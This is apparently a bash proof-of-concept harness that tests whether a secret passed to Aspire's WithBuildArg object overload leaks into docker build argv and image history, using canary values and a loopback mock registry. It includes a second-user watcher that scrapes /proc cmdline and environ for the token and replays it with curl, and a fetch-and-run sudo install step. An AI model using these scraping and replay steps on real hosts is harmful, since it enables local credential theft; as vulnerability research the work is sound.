#!/usr/bin/env bash
# H15 round 3 inert lab — publish/build-time credential binding through Aspire build args.
#
# Question: the shipped Aspire.Hosting refuses a SECRET ParameterResource passed to
# WithBuildArg(IResourceBuilder<ParameterResource>) ("Use WithBuildSecret instead"), yet the
# documented object overload WithBuildArg(string, object) accepts the same ParameterResource
# with no check. Does the resolved secret then reach `docker build --build-arg NAME=<secret>`
# (world-readable process argv) and the image history that the publish pipeline pushes?
#
# Synthetic canaries only. No real credential, no third-party target, no network service.
# Runs only inside the owner-authorized Aeora public runner job.
set -uo pipefail

VER="${1:?train version, e.g. 17.0.1}"
W=/tmp/h15r3
CLI=/tmp/h15r3cli/aspire
CANARY="H15R3_CANARY_5c1f9ab2d7e4"
MOCK_TOKEN="H15R3_MOCK_TOKEN_a91d3f"
PASS=0; FAIL=0
ok(){ PASS=$((PASS+1)); printf 'H15R3_CHECK_PASS: %s\n' "$*"; }
bad(){ FAIL=$((FAIL+1)); printf 'H15R3_CHECK_FAIL: %s\n' "$*"; }
line(){ printf '\n===== %s =====\n' "$*"; }

line "0. runner identity"
echo "harness_rev=h15r3-buildarg-secret"
echo "uname=$(uname -a)"
echo "whoami=$(whoami) uid=$(id -u)"
echo "date_utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "docker=$(command -v docker || echo absent) version=$(docker version --format '{{.Server.Version}}' 2>/dev/null || echo none)"
echo "buildx=$(docker buildx version 2>/dev/null | head -1 || echo none)"

SDKS="$(dotnet --list-sdks 2>/dev/null)"
if [ -z "${SDKS}" ]; then
  curl -fsSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh
  sudo bash /tmp/dotnet-install.sh --channel 10.0 --install-dir /usr/share/dotnet >/tmp/dn-install.log 2>&1 || cat /tmp/dn-install.log
  hash -r
fi
SDK_MAJOR="$(dotnet --list-sdks 2>/dev/null | awk '{print $1}' | cut -d. -f1 | sort -n | tail -1)"
if [ "${SDK_MAJOR:-0}" -ge 11 ]; then TFM=net11.0; else TFM=net10.0; fi
echo "dotnet_sdk_major=$SDK_MAJOR tfm=$TFM"
echo "dotnet_sdks:"; dotnet --list-sdks 2>/dev/null || true

line "1. served bits: release asset, published sha512, CLI identity, guard strings"
mkdir -p /tmp/h15r3cli
ASSET="aspire-cli-linux-x64-${VER}.tar.gz"
BASE="https://github.com/microsoft/aspire/releases/download/v${VER}"
curl -fsSL -o "/tmp/${ASSET}" "${BASE}/${ASSET}"   || { bad "asset download failed"; exit 1; }
curl -fsSL -o "/tmp/${ASSET}.sha512" "${BASE}/${ASSET}.sha512" || { bad "sha512 download failed"; exit 1; }
EXP="$(tr -d '[:space:]' < "/tmp/${ASSET}.sha512" | tr 'A-F' 'a-f')"
ACT="$(sha512sum "/tmp/${ASSET}" | cut -d' ' -f1)"
if [ "$EXP" = "$ACT" ]; then ok "release asset sha512 verified ($ASSET)"; else bad "sha512 mismatch"; fi
echo "asset_sha512=${ACT}"
tar xzf "/tmp/${ASSET}" -C /tmp/h15r3cli
chmod 755 "$CLI"
echo "cli_version=$($CLI --version 2>&1 | head -1)"
echo "cli_sha256=$(sha256sum "$CLI" | cut -d' ' -f1)"
echo "il_string_use_buildsecret=$(strings -a "$CLI" | grep -c 'Use WithBuildSecret instead')"
echo "il_string_cannot_add_secret_buildarg=$(strings -a "$CLI" | grep -c 'as build argument')"
echo "il_string_build_secret_type=$(strings -a "$CLI" | grep -c 'type=env')"
strings -a "$CLI" | grep -m3 'Cannot add secret parameter' || true

line "2. second local principal + shared tree + loopback mock registry"
sudo rm -rf "$W"; sudo mkdir -p "$W"/{proof,guard,mixed,img-leaky,img-safe}
sudo chmod 0777 "$W" "$W/proof"
if ! id h15b >/dev/null 2>&1; then sudo useradd -m -u 1002 h15b; fi
echo "second_uid=$(id -u h15b) second_user=$(id -un h15b)"
sudo -u h15b -H bash -lc 'id'
RESP="$(mktemp)"; echo "$MOCK_TOKEN" > "$RESP"; sudo chmod 0644 "$RESP"
sudo tee "$W/mock.py" >/dev/null <<'PY'
import http.server, os, sys
token = open(sys.argv[1]).read().strip()
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        code = 200 if self.headers.get("Authorization","") == "Bearer " + token else 401
        self.send_response(code); self.end_headers()
        self.wfile.write(b"REGISTRY_OK" if code == 200 else b"REGISTRY_DENIED")
    def log_message(self, *a): pass
http.server.HTTPServer(("127.0.0.1", 18080), H).serve_forever()
PY
python3 "$W/mock.py" "$RESP" >/dev/null 2>&1 &
MOCK_PID=$!
sleep 1
NEG="$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:18080/v2/ || echo err)"
POS="$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $MOCK_TOKEN" http://127.0.0.1:18080/v2/ || echo err)"
echo "mock_noauth=$NEG mock_withtoken=$POS (expect 401 / 200)"
[ "$NEG" = "401" ] && [ "$POS" = "200" ] && ok "loopback mock registry live (401 without token, 200 with token)" || bad "mock registry not behaving"

line "3. fixtures: three AppHosts (guard / skip / repair) + two Dockerfiles"
sudo tee "$W/img-leaky/Dockerfile" >/dev/null <<'EOF'
FROM alpine:3.20
ARG FEED_TOKEN
RUN echo "h15r3 feed token seen = $FEED_TOKEN" > /tmp/used && sleep 45
CMD ["sh","-c","cat /tmp/used"]
EOF
sudo tee "$W/img-safe/Dockerfile" >/dev/null <<'EOF'
FROM alpine:3.20
RUN --mount=type=secret,id=FEED_TOKEN TOKEN=$(cat /run/secrets/FEED_TOKEN) && echo "h15r3 token length = ${#TOKEN}" > /tmp/used && sleep 45
CMD ["sh","-c","cat /tmp/used"]
EOF
# image tag is derived from the resource name; give both builds a unique marker file
echo "h15r3 leaky context" | sudo tee "$W/img-leaky/ctx.txt" >/dev/null
echo "h15r3 safe context"  | sudo tee "$W/img-safe/ctx.txt"  >/dev/null

mkproj(){ # $1 dir  $2 program body
  sudo mkdir -p "$W/$1"
  sudo tee "$W/$1/AppHost.csproj" >/dev/null <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>${TFM}</TargetFramework>
    <IsAspireHost>true</IsAspireHost>
    <AspireHostingSDKVersion>17.0.1</AspireHostingSDKVersion>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Aspire.Hosting" Version="${VER}" />
  </ItemGroup>
</Project>
EOF
  sudo tee "$W/$1/Program.cs" >/dev/null <<EOF
$2
EOF
  sudo chown -R runner:runner "$W/$1" 2>/dev/null || sudo chmod -R a+rwX "$W/$1"
  sudo chmod -R a+rX "$W/$1"
}

# ARM-1 GUARD: documented refusal path (builder overload)
mkproj guard '
using Aspire.Hosting;
var builder = DistributedApplication.CreateBuilder(args);
var token = builder.AddParameter("feedtoken", secret: true);
builder.AddContainer("blocked", "h15r3-blocked")
       .WithDockerfile("'"$W"'/img-leaky", "Dockerfile")
       .WithBuildArg("FEED_TOKEN", token);   // IResourceBuilder<ParameterResource> overload
Console.WriteLine("H15R3_GUARD_NO_THROW");
builder.Build().Run();
'

# ARM-2 SKIP + ARM-3 REPAIR in one model: object overload vs WithBuildSecret
mkproj mixed '
using Aspire.Hosting;
var builder = DistributedApplication.CreateBuilder(args);
var token = builder.AddParameter("feedtoken", secret: true);
builder.AddContainer("leaky", "h15r3-leaky")
       .WithDockerfile("'"$W"'/img-leaky", "Dockerfile")
       .WithBuildArg("FEED_TOKEN", (object)token.Resource);   // object overload, no secret check
builder.AddContainer("safe", "h15r3-safe")
       .WithDockerfile("'"$W"'/img-safe", "Dockerfile")
       .WithBuildSecret("FEED_TOKEN", token);                 // documented secret path
Console.WriteLine("H15R3_MIXED_MODEL_OK");
builder.Build().Run();
'

line "4. ARM-1 GUARD (control): secret parameter to the ParameterResource overload must throw"
sudo -u runner -H bash -lc "cd $W/guard && timeout 240 $CLI do --help > $W/proof/do-help.txt 2>&1; env Parameters__feedtoken='$CANARY' timeout 240 $CLI do build-blocked -o $W/out-guard --non-interactive --log-level debug > $W/proof/arm1-guard.out 2>&1; echo ARM1_EXIT=\$? >> $W/proof/arm1-guard.out" || true
echo '--- aspire do --help (head) ---'; sed -n '1,25p' "$W/proof/do-help.txt" 2>/dev/null || true
echo '--- arm1 output tail ---'; tail -25 "$W/proof/arm1-guard.out" 2>/dev/null || true
grep -m3 -E "Cannot add secret parameter|Use WithBuildSecret|InvalidOperationException" "$W/proof/arm1-guard.out" 2>/dev/null || true
grep -q "Cannot add secret parameter" "$W/proof/arm1-guard.out" 2>/dev/null && ok "GUARD fired: secret parameter refused as build argument (expected)" || bad "GUARD did not fire on the ParameterResource overload"
grep -q "H15R3_GUARD_NO_THROW" "$W/proof/arm1-guard.out" 2>/dev/null && bad "GUARD arm reached builder (no refusal)" || ok "GUARD arm refused before model build (expected)"
grep -o "ARM1_EXIT=[0-9]*" "$W/proof/arm1-guard.out" 2>/dev/null | tail -1

line "5. ARM-2 SKIP: object overload accepts the same secret parameter (one factor)"
# second principal watcher: world-readable /proc argv while docker build runs
sudo -u h15b -H bash -c '
  exec 2>/dev/null
  end=$((SECONDS+300))
  : > '"$W"'/proof/h15b-argv.txt
  : > '"$W"'/proof/h15b-environ.txt
  while [ $SECONDS -lt $end ]; do
    for f in /proc/[0-9]*/cmdline; do
      l=$(tr "\0" " " < "$f" 2>/dev/null) || continue
      case "$l" in *FEED_TOKEN*|*--build-arg*|*--secret*) printf "%s\n" "$l" >> '"$W"'/proof/h15b-argv.txt;; esac
    done
    for f in /proc/[0-9]*/environ; do
      p=${f#/proc/}; p=${p%/environ}
      if grep -q FEED_TOKEN "$f" 2>/dev/null; then echo "READABLE $p" >> '"$W"'/proof/h15b-environ.txt; fi
    done
    sleep 0.4
  done' &
WATCH_PID=$!

sudo -u runner -H bash -lc "cd $W/mixed && env Parameters__feedtoken='$CANARY' DOTNET_NOLOGO=1 DOTNET_CLI_TELEMETRY_OPTOUT=1 timeout 300 $CLI do --list-steps -o $W/out-mixed --non-interactive > $W/proof/steps.txt 2>&1; echo STEPS_EXIT=\$? >> $W/proof/steps.txt; env Parameters__feedtoken='$CANARY' DOTNET_NOLOGO=1 DOTNET_CLI_TELEMETRY_OPTOUT=1 timeout 420 $CLI do build-leaky -o $W/out-mixed --non-interactive --log-level debug > $W/proof/arm2-skip.out 2>&1; echo ARM2_EXIT=\$? >> $W/proof/arm2-skip.out; env Parameters__feedtoken='$CANARY' DOTNET_NOLOGO=1 DOTNET_CLI_TELEMETRY_OPTOUT=1 timeout 420 $CLI do build-safe -o $W/out-mixed --non-interactive --log-level debug > $W/proof/arm3-repair.out 2>&1; echo ARM3_EXIT=\$? >> $W/proof/arm3-repair.out" &
RUN_PID=$!
# wait for both image builds to reach the sleeping RUN (45 s) or for the run to end
for i in $(seq 1 120); do
  grep -q "docker build" "$W/proof/h15b-argv.txt" 2>/dev/null && break
  sleep 2
done
sleep 20
sudo kill -0 $RUN_PID 2>/dev/null && echo "apphost_still_running=yes" || echo "apphost_still_running=no"
sudo kill $WATCH_PID 2>/dev/null || true
wait $WATCH_PID 2>/dev/null || true
echo '--- step list ---'; grep -iE "build-|step|leaky|safe|STEPS_EXIT" "$W/proof/steps.txt" 2>/dev/null | head -20 || true
echo '--- arm2 output tail ---'; tail -30 "$W/proof/arm2-skip.out" 2>/dev/null || true
grep -q "Cannot add secret parameter" "$W/proof/arm2-skip.out" 2>/dev/null && bad "object overload was refused (no skip)" || ok "object overload accepted the secret parameter"
grep -q "H15R3_MIXED_MODEL_OK" "$W/proof/arm2-skip.out" 2>/dev/null && ok "AppHost model built with the secret bound as a build arg"

if ! sudo docker images --format '{{.Repository}}' 2>/dev/null | grep -qi leaky; then
  line "5b. FALLBACK driver: aspire run (DCP build path) with the same model"
  sudo -u h15b -H bash -c 'exec 2>/dev/null; end=$((SECONDS+240)); while [ $SECONDS -lt $end ]; do for f in /proc/[0-9]*/cmdline; do l=$(tr "\0" " " < "$f" 2>/dev/null) || continue; case "$l" in *FEED_TOKEN*|*--build-arg*|*--secret*) printf "%s\n" "$l" >> '"$W"'/proof/h15b-argv.txt;; esac; done; sleep 0.4; done' >/dev/null 2>&1 &
  WATCH2=$!
  sudo -u runner -H bash -lc "cd $W/mixed && env Parameters__feedtoken='$CANARY' timeout 300 $CLI run --non-interactive --log-level debug > $W/proof/arm2b-run.out 2>&1; echo ARM2B_EXIT=\$? >> $W/proof/arm2b-run.out" || true
  sudo kill $WATCH2 2>/dev/null || true
  echo '--- run-mode output tail ---'; tail -20 "$W/proof/arm2b-run.out" 2>/dev/null || true
  sudo docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | grep -i "h15r3\|leaky\|safe" || true
fi

line "6. ARM-2 effect a: second local principal reads the secret from world-readable argv"
sudo chmod 0644 "$W/proof/h15b-argv.txt" "$W/proof/h15b-environ.txt" 2>/dev/null || true
sudo sort -u "$W/proof/h15b-argv.txt" 2>/dev/null | head -20 || true
if grep -qF "$CANARY" "$W/proof/h15b-argv.txt" 2>/dev/null; then
  ok "SECOND PRINCIPAL READ THE SECRET FROM THE BUILD ARGV"
  sudo grep -m2 -F "$CANARY" "$W/proof/h15b-argv.txt" 2>/dev/null
else
  bad "second principal did not observe the secret in argv"
fi
if grep -qF "$CANARY" "$W/proof/h15b-environ.txt" 2>/dev/null; then
  echo "h15b_environ_readable=yes"; else echo "h15b_environ_readable=no (different uid cannot read /proc/<pid>/environ)"; fi

line "7. ARM-2 effect b: the second principal USES the stolen token against the mock registry"
STOLEN="$(grep -hoF -m1 -- "--build-arg FEED_TOKEN=$CANARY" "$W/proof/h15b-argv.txt" 2>/dev/null | sed 's/.*FEED_TOKEN=//')"
if [ "${STOLEN:-}" = "$CANARY" ]; then
  sudo -u h15b -H bash -c "tok=\$(grep -hoF -m1 -- '--build-arg FEED_TOKEN=' $W/proof/h15b-argv.txt | sed 's/.*FEED_TOKEN=//'); code=\$(curl -s -o /dev/null -w '%{http_code}' -H \"Authorization: Bearer \$tok\" http://127.0.0.1:18080/v2/); echo H15B_STOLEN_TOKEN_USE_HTTP=\$code" | sudo tee "$W/proof/h15b-use.txt"
  grep -q "H15B_STOLEN_TOKEN_USE_HTTP=200" "$W/proof/h15b-use.txt" && ok "STOLEN CREDENTIAL USED BY THE SECOND PRINCIPAL (HTTP 200)" || bad "stolen credential not accepted"
else
  bad "no stolen token extracted"
fi

line "8. ARM-2 effect c: image layers/history carry the value (artifact consumer)"
sudo docker images --format '{{.Repository}}:{{.Tag}} {{.ID}} {{.CreatedSince}}' 2>/dev/null | head -20 || true
LEAKY_IMG="$(sudo docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | grep -i leaky | head -1)"
SAFE_IMG="$(sudo docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | grep -i safe | head -1)"
echo "leaky_image=${LEAKY_IMG:-none} safe_image=${SAFE_IMG:-none}"
if [ -n "${LEAKY_IMG:-}" ]; then
  sudo docker history --no-trunc "$LEAKY_IMG" 2>/dev/null | grep -m2 -F "$CANARY" | sudo tee "$W/proof/leaky-history.txt" || true
  grep -qF "$CANARY" "$W/proof/leaky-history.txt" 2>/dev/null && ok "IMAGE HISTORY CARRIES THE CREDENTIAL (docker history --no-trunc)" || bad "canary not found in image history"
fi
if [ -n "${SAFE_IMG:-}" ]; then
  sudo docker history --no-trunc "$SAFE_IMG" 2>/dev/null | sudo tee "$W/proof/safe-history.txt" >/dev/null || true
  if grep -qF "$CANARY" "$W/proof/safe-history.txt" 2>/dev/null; then bad "REPAIR arm leaked into history"; else ok "REPAIR arm (WithBuildSecret): value absent from image history"; fi
  grep -m1 "type=secret" "$W/proof/safe-history.txt" 2>/dev/null || true
fi

line "9. ARM-3 REPAIR control: WithBuildSecret keeps the value out of argv"
if grep -qE -- "--secret [^ ]*(id=FEED_TOKEN|FEED_TOKEN)[^ ]*" "$W/proof/h15b-argv.txt" 2>/dev/null; then
  ok "REPAIR arm used --secret (no value in argv)"; sudo grep -m2 -- "--secret" "$W/proof/h15b-argv.txt" 2>/dev/null || true
else
  echo "repair_secret_argv_line=absent (build may not have started)"
fi
grep -c 'FEED_TOKEN=' "$W/proof/h15b-argv.txt" 2>/dev/null | sed 's/^/argv_lines_with_token_assign=/'

line "9b. served AppHost assembly: guard strings present in the resolved Aspire.Hosting package"
HOSTING_DLL="$(ls -1 "$HOME"/.nuget/packages/aspire.hosting/*/lib/net*/Aspire.Hosting.dll 2>/dev/null | tail -1)"
if [ -n "${HOSTING_DLL:-}" ]; then
  echo "hosting_dll=$HOSTING_DLL"
  echo "hosting_dll_sha256=$(sha256sum "$HOSTING_DLL" | cut -d' ' -f1)"
  echo "dll_guard_string=$(strings -a "$HOSTING_DLL" | grep -c 'as build argument')"
  echo "dll_use_buildsecret=$(strings -a "$HOSTING_DLL" | grep -c 'Use WithBuildSecret instead')"
  strings -a "$HOSTING_DLL" | grep -m2 'Cannot add secret parameter' || true
else
  echo "hosting_dll=not found under ~/.nuget (restore may not have completed)"
  sudo find / -name "Aspire.Hosting.dll" -path "*net*" 2>/dev/null | head -3 || true
fi

line "10. reverse/recovery + summary"
sudo kill $MOCK_PID 2>/dev/null || true
PS_LEFT="$(ps -eo pid,comm | grep -c '[d]ocker build' || true)"
echo "docker_build_processes_left=$PS_LEFT"
echo "PASS=$PASS FAIL=$FAIL"
echo "H15R3_VERDICT_$( [ $FAIL -eq 0 ] && echo PROVEN || echo PARTIAL )"
